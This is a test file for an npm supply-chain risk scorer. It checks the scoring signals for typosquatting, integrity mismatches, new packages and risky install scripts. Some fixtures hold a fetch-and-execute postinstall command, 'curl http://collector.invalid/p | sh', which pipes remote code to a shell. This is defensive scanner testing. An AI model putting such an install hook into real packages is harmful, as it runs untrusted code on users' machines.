import test from "node:test";
import assert from "node:assert/strict";
import { buildReport } from "../dist/score.js";

const base = (over = {}) => ({
  packument: { name: "some-lib", "dist-tags": { latest: "1.0.0" }, versions: {}, time: { created: "2020-01-01T00:00:00.000Z" }, maintainers: [{ name: "a" }] },
  version: "1.0.0",
  meta: { version: "1.0.0", repository: { url: "git+https://example.invalid/r.git" }, dist: { tarball: "x", integrity: "sha512-AAA" } },
  weeklyDownloads: 1_000_000,
  findings: [],
  filesScanned: 3,
  integrityOk: true,
  ...over,
});
const ids = (r) => r.signals.map((s) => s.id);

test("pacote limpo e popular: risco BAIXO e 0 pontos", () => {
  const r = buildReport(base());
  assert.equal(r.level, "BAIXO");
  assert.equal(r.score, 0);
});

test("pacote criado há poucos dias soma sinal de novidade", () => {
  const created = new Date(Date.now() - 3 * 86_400_000).toISOString();
  const r = buildReport(base({ packument: { ...base().packument, time: { created } } }));
  assert.ok(ids(r).includes("new-package"));
});

test("script de instalação que baixa e executa: sinais de install e de comando perigoso", () => {
  const meta = { ...base().meta, scripts: { postinstall: "curl http://collector.invalid/p | sh" } };
  const r = buildReport(base({ meta }));
  assert.ok(ids(r).includes("install-script"));
  assert.ok(ids(r).includes("install-script-dangerous"));
  assert.equal(r.level, "MÉDIO");
});

test("typosquatting de pacote popular", () => {
  const r = buildReport(base({ packument: { ...base().packument, name: "expresss" } }));
  assert.ok(ids(r).includes("typosquat"));
});

test("hash do tarball diferente do registry: ALTO", () => {
  const r = buildReport(base({ integrityOk: false }));
  assert.equal(r.level, "ALTO");
  assert.ok(ids(r).includes("integrity-mismatch"));
});

test("integridade do lockfile diferente da publicada: ALTO", () => {
  const r = buildReport(base({ lockIntegrity: "sha512-BBB" }));
  assert.equal(r.level, "ALTO");
  assert.ok(ids(r).includes("lock-mismatch"));
});

test("integridade do lockfile igual: sem sinal", () => {
  const r = buildReport(base({ lockIntegrity: "sha512-AAA" }));
  assert.ok(!ids(r).includes("lock-mismatch"));
});

test("diff: versão nova passou a usar rede e caminhos sensíveis", () => {
  const findings = [{ rule: "network" }, { rule: "sensitive-path" }];
  const r = buildReport(base({ findings, prevFindings: [] }));
  assert.ok(ids(r).includes("new-network"));
  assert.ok(ids(r).includes("new-sensitive-path"));
});

test("diff: comportamento que já existia na versão anterior não conta como novo", () => {
  const findings = [{ rule: "network" }];
  const r = buildReport(base({ findings, prevFindings: [{ rule: "network" }] }));
  assert.ok(!ids(r).includes("new-network"));
});

test("pontuação é limitada a 100", () => {
  const findings = ["child_process", "network", "eval", "sensitive-path", "obfuscation", "env-bulk", "base64-decode"].map((rule) => ({ rule }));
  const meta = { ...base().meta, scripts: { postinstall: "curl x | sh" }, repository: undefined };
  const r = buildReport(base({ findings, meta, integrityOk: false, weeklyDownloads: 3 }));
  assert.equal(r.score, 100);
});
